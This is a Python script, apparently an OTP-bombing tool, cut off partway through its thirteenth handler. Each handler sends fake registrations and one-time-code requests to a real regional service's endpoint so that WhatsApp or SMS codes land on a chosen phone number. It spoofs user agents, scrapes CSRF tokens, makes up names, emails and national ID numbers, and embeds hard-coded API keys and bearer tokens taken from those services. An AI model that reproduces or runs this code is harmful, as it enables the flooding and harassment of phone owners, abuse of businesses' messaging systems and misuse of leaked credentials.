#!/usr/bin/env python3

import requests
import uuid
import random
import string
import time
import re
import urllib.parse
import json

from utils import fmt_08, fmt_nocode, fmt_plus, fmt_phone_only, get_public_ip, extract_csrf, get_random_user_agent, get_headers_with_random_ua

RATE_LIMIT_KEYWORDS = ['rate limit', 'too many', 'try again', 'limit', 'exceeded', 'banned', 'blocked']

# ==================== HANDLER 1: HRS-BRE ====================
def send_hrsbre_otp(phone_08):
    BASE_URL = "https://career.hrs-bre.site"
    SIGN_UP_PAGE = f"{BASE_URL}/auth/sign_up"
    SIGN_UP_URL = f"{BASE_URL}/auth/sign_up_action"
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Mobile Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7",
        "Origin": "https://career.hrs-bre.site",
        "Referer": SIGN_UP_PAGE,
        "Upgrade-Insecure-Requests": "1",
        "Cache-Control": "max-age=0",
        "sec-ch-ua": '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
        "sec-ch-ua-mobile": "?1",
        "sec-ch-ua-platform": '"Android"',
    }
    session = requests.Session()
    try:
        r = session.get(SIGN_UP_PAGE, headers=headers, timeout=15)
        if r.status_code != 200:
            return None, None
    except Exception as e:
        return None, None
    nik = ''.join(random.choices(string.digits, k=16))
    email = ''.join(random.choices(string.ascii_lowercase, k=8)) + "@" + random.choice(["gmail.com", "yahoo.com", "mailnesia.com"])
    username = ''.join(random.choices(string.ascii_letters, k=8))
    password = 'Aa1' + ''.join(random.choices(string.ascii_letters + string.digits + "#$%&!", k=7))
    boundary = "----WebKitFormBoundary" + ''.join(random.choices(string.ascii_letters + string.digits, k=16))
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="nik"\r\n\r\n{nik}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="email"\r\n\r\n{email}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="whatsapp"\r\n\r\n{phone_08}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="username"\r\n\r\n{username}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="password"\r\n\r\n{password}\r\n'
        f"--{boundary}--\r\n"
    )
    headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
    try:
        resp = session.post(SIGN_UP_URL, headers=headers, data=body, timeout=15)
        return resp.status_code, resp.text
    except Exception as e:
        return None, None

# ==================== HANDLER 2: ERAFONE ====================
def send_erafone_otp(phone_number):
    API_URL = "https://jeanne.eraspace.com/customers/v2.1/otp/request"
    headers = {
        "Host": "jeanne.eraspace.com",
        "otp-client": "erafone",
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Mobile Safari/537.36",
        "sec-ch-ua-platform": '"Android"',
        "Authorization": "Basic Y3VzdGJhc2ljOk9MV2llWlVvQlA=",
        "otp-provider": "whatsapp",
        "signature": "d2afc6a94fc469d0633f477ed2a73a155bc379d8d138d5e9885a2b612bb3d077",
        "sec-ch-ua": '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
        "sec-ch-ua-mobile": "?1",
        "source": "erafone",
        "device-id": "c1aab237-131a-4965-9838-116eb9788000",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
        "sms-client": "erafone",
        "platform": "erafone-web",
        "Origin": "https://erafone.com",
        "Referer": "https://erafone.com/",
        "Accept-Encoding": "gzip, deflate, br, zstd",
        "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7",
    }
    payload = {
        "identifier": phone_number,
        "type": "identifier_validation"
    }
    try:
        resp = requests.post(API_URL, headers=headers, json=payload, timeout=15)
        return resp.status_code, resp.json() if resp.headers.get('content-type','').startswith('application/json') else resp.text
    except Exception as e:
        return None, {"error": str(e)}

# ==================== HANDLER 3: PLANETBAN ====================
def send_planetban_otp(phone_number):
    url = "https://api.planetban.com/website/customer/request-otp"
    headers = {
        "Content-Type": "application/json",
        "Origin": "https://planetban.com",
        "User-Agent": get_random_user_agent(),
        "Accept": "application/json, text/plain, */*",
        "Accept-Encoding": "gzip, deflate, br, zstd",
        "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7",
        "Connection": "keep-alive",
    }
    payload = {
        "name": "Test",
        "phone": phone_number,
        "password": "Test123",
        "purpose": "register",
        "method": "whatsapp"
    }
    try:
        session = requests.Session()
        session.headers.update(headers)
        resp = session.post(url, json=payload, timeout=15)
        return resp
    except Exception as e:
        return None

# ==================== HANDLER 4: TUNEUP ====================
def send_tuneup_otp(phone_number):
    url = "https://api.tuneup.id/v1/mitra/register/send-otp"
    headers = {
        "Origin": "https://dashboard.tuneup.id",
        "Referer": "https://dashboard.tuneup.id/",
        "User-Agent": get_random_user_agent(),
        "Accept": "application/json, text/plain, */*",
        "sec-ch-ua": '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
        "sec-ch-ua-platform": '"Android"',
        "sec-ch-ua-mobile": "?1",
    }
    name = ''.join(random.choices(string.ascii_lowercase, k=8))
    company = "PT " + name.capitalize()
    data = {
        "company_name": company,
        "owner_name": name.capitalize(),
        "address": ''.join(random.choices(string.ascii_letters + string.digits, k=10)),
        "email": name + "@mailnesia.com",
        "phone_number": phone_number,
        "province_code": "32",
        "city_code": "32.04",
        "subscription_id": "undefined",
        "channel": "whatsapp",
        "agreement": "true",
        "service_categories[]": "3",
    }
    resp = requests.post(url, data=data, headers=headers, timeout=15)
    return resp

# ==================== HANDLER 5: HASHMICRO ====================
def generate_hashmicro_payload(phone_number):
    name = 'User' + ''.join(random.choices(string.ascii_letters, k=5))
    email = f'{name.lower()}@gmail.com'
    company = 'PT ' + name
    return {
        'medium':'55','type_button':'mulai-konsultasi','fullname':name,
        'phonenumber':phone_number,'email':email,'companyname':company,
        'company_size':'small','solution':'43','industry':random.choice(['178','179','180']),
        'message':'Test','country':'100','clr_id':random.choice(['mq51xj8x-WzwfG4IcQKi0c056','abc123']),
        'campaigndata':'HashMicro','fvis':'https://www.hashmicro.com/?utm_source=chatgpt.com',
        'sfpvis':'https://www.hashmicro.com/?utm_source=chatgpt.com',
        'blvis':'https://www.hashmicro.com/id/terimakasih/','gclid':'','gbraid':'','wbraid':'',
        'campaign':'','pmax_counter':'0','ads_counter':'0','sitelink_counter':'0','fbads_counter':'0',
        'blog_counter':'0','gdn_counter':'0','source':'143',
        'user_agent':'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Mobile Safari/537.36',
        'duration_page':str(random.randint(100000,900000)),'blp_medium':'120','user_device':'mobile',
        'scroll_depth':'100','userjourney':time.strftime('%Y-%m-%dT%H:%M:%S.000Z') + ' | /id/tour-produk-gratis/',
        'visitorcountry':'100','lvis':'https://www.hashmicro.com/id/tour-produk-gratis/?medium=web-form-header',
        'hmregion':'','conversion_tracked':'Yes','fingerprint':uuid.uuid4().hex,'scale':'small',
        'position':'43','team':'6','honeypot':'','ipaddrs':get_public_ip(),'uip':get_public_ip(),
        'OngoingId':'','provn':'Jakarta'
    }

def send_hashmicro_otp(phone_number):
    return generate_hashmicro_payload(phone_number)

# ==================== HANDLER 6: KLOOK ====================
def send_klook_otp(phone_number):
    formatted = phone_number
    url = "https://www.klook.com/v2/userapisrv/public/verification/code/send?trace_id=" + str(uuid.uuid4())
    headers = {
        "Host": "www.klook.com",
        "x-klook-user-residence": "15_SG",
        "sec-ch-ua-platform": "\"Android\"",
        "sec-ch-ua": "\"Chromium\";v=\"148\", \"Google Chrome\";v=\"148\", \"Not/A)Brand\";v=\"99\"",
        "x-klook-request-id": str(uuid.uuid4())[:12].replace('-','')[:6] + "_" + str(uuid.uuid4())[:6].replace('-',''),
        "sec-ch-ua-mobile": "?1",
        "baggage": "sentry-environment=production,sentry-release=usercenter_20260604_684061b7,sentry-public_key=d39c561235fbd838c4dc84cd11977fb9,sentry-trace_id=0aad749014c94a31be835687fe4834c7",
        "sentry-trace": "0aad749014c94a31be835687fe4834c7-865f051a00519a68",
        "x-klook-page-open-id": "",
        "x-klook-host": "www.klook.com",
        "x-requested-with": "XMLHttpRequest",
        "x-klook-traffic-channel": "aid_87721",
        "accept": "application/json, text/plain, */*",
        "content-type": "application/json",
        "token": "",
        "x-klook-affiliate-aid": "87721",
        "x-platform": "mobile",
        "cache-control": "no-cache",
        "x-klook-kepler-id": str(uuid.uuid4()),
        "accept-language": "en_SG",
        "currency": "SGD",
        "x-klook-tint": '{}',
        "user-agent": get_random_user_agent(),
        "x-klook-affiliate-pid": "",
        "x-klook-market": "global",
        "version": "5.6",
        "_pt": str(uuid.uuid4()),
        "origin": "https://www.klook.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.klook.com/en-SG/signin/?aid=87721",
    }
    cookies = {
        "kepler_id": str(uuid.uuid4()),
        "klk_currency": "SGD",
        "klk_rdc": "SG",
        "k_tff_ch": "aid_87721",
        "_gid": "GA1.2." + str(random.randint(1000000000,9999999999)),
        "klk_sessionid": "MQ." + str(uuid.uuid4().hex)[:32],
        "_ga": "GA1.1." + str(random.randint(1000000000,9999999999)) + "." + str(int(time.time())),
    }
    payload = {
        "action": "login_register",
        "type": 1,
        "rcv": formatted,
        "is_resend": False,
        "payload": {
            "mobile": formatted,
            "term_ids": [330],
            "mobile_token": "",
            "invite_code": ""
        },
        "_rc": "",
        "rcv_token": ""
    }
    resp = requests.post(url, json=payload, headers=headers, cookies=cookies, timeout=15)
    return resp

# ==================== HANDLER 7: INTERNET RAKYAT ====================
def send_internetrakyat_otp(phone_08):
    base_url = "https://internetrakyat.id"
    register_page = f"{base_url}/auth/register"
    api_url = f"{base_url}/api/app/auth/send-otp-register"

    headers = {
        "Host": "internetrakyat.id",
        "Connection": "keep-alive",
        "sec-ch-ua-platform": "\"Android\"",
        "User-Agent": get_random_user_agent(),
        "Accept": "application/json, text/plain, */*",
        "sec-ch-ua": "\"Chromium\";v=\"148\", \"Google Chrome\";v=\"148\", \"Not/A)Brand\";v=\"99\"",
        "Content-Type": "application/json",
        "x-api-key": "280999!FTTH",
        "sec-ch-ua-mobile": "?1",
        "Origin": "https://internetrakyat.id",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": register_page,
        "Accept-Encoding": "gzip, deflate, br, zstd",
        "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7",
    }

    session = requests.Session()
    try:
        session.get(register_page, headers={"User-Agent": get_random_user_agent()}, timeout=10)
    except:
        pass

    payload = {"phone_number": phone_08}
    try:
        resp = session.post(api_url, headers=headers, json=payload, timeout=15)
        return resp
    except:
        return None

# ==================== HANDLER 8: ULTRAMILK ====================
def send_ultramilk_register(phone_number):
    url = "https://ultramilk-clp.kata.ai/api/ultramilk/register"
    name = 'User' + ''.join(random.choices(string.ascii_lowercase, k=4))
    email = name.lower() + '@gmail.com'
    password = 'Pass' + ''.join(random.choices(string.ascii_letters + string.digits, k=6)) + '@1'
    headers = {
        "Host": "ultramilk-clp.kata.ai",
        "sec-ch-ua-platform": "\"Android\"",
        "authorization": "Bearer undefined",
        "user-agent": get_random_user_agent(),
        "accept": "application/json, text/plain, */*",
        "sec-ch-ua": "\"Chromium\";v=\"148\", \"Google Chrome\";v=\"148\", \"Not/A)Brand\";v=\"99\"",
        "content-type": "application/json; charset=UTF-8",
        "sec-ch-ua-mobile": "?1",
        "origin": "https://www.icownicpatch.com",
        "sec-fetch-site": "cross-site",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.icownicpatch.com/",
    }
    payload = {
        "name": name,
        "email": email,
        "password": password,
        "phone_number": phone_number,
        "portal": "IcownicPatch",
        "is_consent": True
    }
    resp = requests.post(url, json=payload, headers=headers, timeout=15)
    return resp

# ==================== HANDLER 9: KANIVA ====================
def send_kaniva_otp(number_08, name):
    sess = requests.Session()
    sess.headers.update({
        "User-Agent": get_random_user_agent(),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language": "id,en-US;q=0.9,en;q=0.8",
    })
    try:
        r = sess.get("https://daftar.kanivainternationalbali.com/register/whatsapp", timeout=15)
        if r.status_code != 200:
            return None
    except:
        return None
    csrf = None
    match = re.search(r'<meta\s+name="csrf-token"\s+content="([^"]+)"', r.text)
    if match:
        csrf = match.group(1)
    else:
        raw = sess.cookies.get("XSRF-TOKEN", "")
        if raw:
            csrf = urllib.parse.unquote(raw)
    if not csrf:
        return None
    otp_url = "https://daftar.kanivainternationalbali.com/register/whatsapp/request-otp"
    headers_otp = {
        "X-XSRF-TOKEN": csrf,
        "X-Inertia": "true",
        "X-Inertia-Version": "56e6482206af61d5490c1118b2876044",
        "X-Requested-With": "XMLHttpRequest",
        "Content-Type": "application/json",
        "Origin": "https://daftar.kanivainternationalbali.com",
        "Referer": "https://daftar.kanivainternationalbali.com/register/whatsapp",
        "Accept": "application/json",
        "User-Agent": get_random_user_agent(),
    }
    payload = {"name": name, "phone": number_08}
    try:
        resp = sess.post(otp_url, json=payload, headers=headers_otp, timeout=15)
        return resp
    except:
        return None

# ==================== HANDLER 10: JEMBATANI ====================
def send_jembatani_otp(phone_number, name, password):
    headers = {
        "Host": "api.jembatani.co.id",
        "sec-ch-ua-platform": "\"Android\"",
        "authorization": "Bearer 4aa440574d1da1687276e697495154499b6eaf6142eaaef007271fcd840aca98",
        "user-agent": get_random_user_agent(),
        "accept": "application/json, text/plain, */*",
        "sec-ch-ua": "\"Chromium\";v=\"148\", \"Google Chrome\";v=\"148\", \"Not/A)Brand\";v=\"99\"",
        "content-type": "application/json",
        "sec-ch-ua-mobile": "?1",
        "origin": "https://jembatani.co.id",
        "sec-fetch-site": "same-site",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://jembatani.co.id/",
    }
    reg_payload = {
        "phone_number": phone_number,
        "name": name,
        "role": "farmer",
        "password": password,
        "password_confirmation": password,
        "consent": "1"
    }
    try:
        reg_resp = requests.post("https://api.jembatani.co.id/v1/register",
                                json=reg_payload, headers=headers, timeout=15)
        if reg_resp.status_code == 200 and '"success":true' in reg_resp.text:
            return reg_resp
    except:
        pass
    resend_payload = {"phone_number": phone_number}
    try:
        resend_resp = requests.post("https://api.jembatani.co.id/v1/regenerate-otp",
                                   json=resend_payload, headers=headers, timeout=15)
        return resend_resp
    except:
        return None

# ==================== HANDLER 11: RCX ====================
def send_rcx_otp(identifier, name, email):
    sess = requests.Session()
    sess.headers.update({
        "User-Agent": get_random_user_agent(),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language": "id,en-US;q=0.9,en;q=0.8",
    })
    try:
        reg_get = sess.get("https://sso.rcx.co.id/register", timeout=15)
        if reg_get.status_code != 200:
            return None
    except:
        return None

    token = None
    if "XSRF-TOKEN" in sess.cookies:
        token = urllib.parse.unquote(sess.cookies["XSRF-TOKEN"])
    if not token:
        match = re.search(r'<meta\s+name="csrf-token"\s+content="([^"]+)"', reg_get.text)
        if match:
            token = match.group(1)
    if not token:
        return None

    url = "https://sso.rcx.co.id/auth/passwordless/request"
    headers = {
        "Cache-Control": "max-age=0",
        "sec-ch-ua": '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
        "sec-ch-ua-mobile": "?1",
        "sec-ch-ua-platform": '"Android"',
        "Upgrade-Insecure-Requests": "1",
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://sso.rcx.co.id",
        "Referer": "https://sso.rcx.co.id/register",
        "User-Agent": get_random_user_agent(),
    }
    data = {
        "_token": token,
        "mode": "register",
        "channel": "whatsapp",
        "name": name,
        "email": email,
        "identifier": identifier
    }
    try:
        resp = sess.post(url, headers=headers, data=data, allow_redirects=False, timeout=15)
        return resp
    except:
        return None

# ==================== HANDLER 12: SAHABAT TEKNISI ====================
def send_sahabatteknisi_otp(phone_number):
    url = "https://www.sahabatteknisi.co.id/api/auth/otp/check-phone"
    headers = {
        "sec-ch-ua-platform": "\"Android\"",
        "x-requested-with": "XMLHttpRequest",
        "user-agent": get_random_user_agent(),
        "accept": "*/*",
        "sec-ch-ua": "\"Chromium\";v=\"148\", \"Google Chrome\";v=\"148\", \"Not/A)Brand\";v=\"99\"",
        "content-type": "application/json",
        "sec-ch-ua-mobile": "?1",
        "origin": "https://www.sahabatteknisi.co.id",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.sahabatteknisi.co.id/checkout/confirm",
    }
    payload = {"phone": phone_number}
    try:
        resp = requests.post(url, json=payload, headers=headers, timeout=15)
        return resp
    except:
        return None

# ==================== HANDLER 13: AUTO2000 ====================
def send_auto2000_otp(phone_08):
    url = "https://auto2000.co.id/api/customer/v1/saphybris/whatsapp/generate-otp"
    headers = {
        "Host": "auto2000.co.id",
        "sec-ch-ua-platform": '"Android"',
        "sec-ch-ua": '"Chromium";v="14
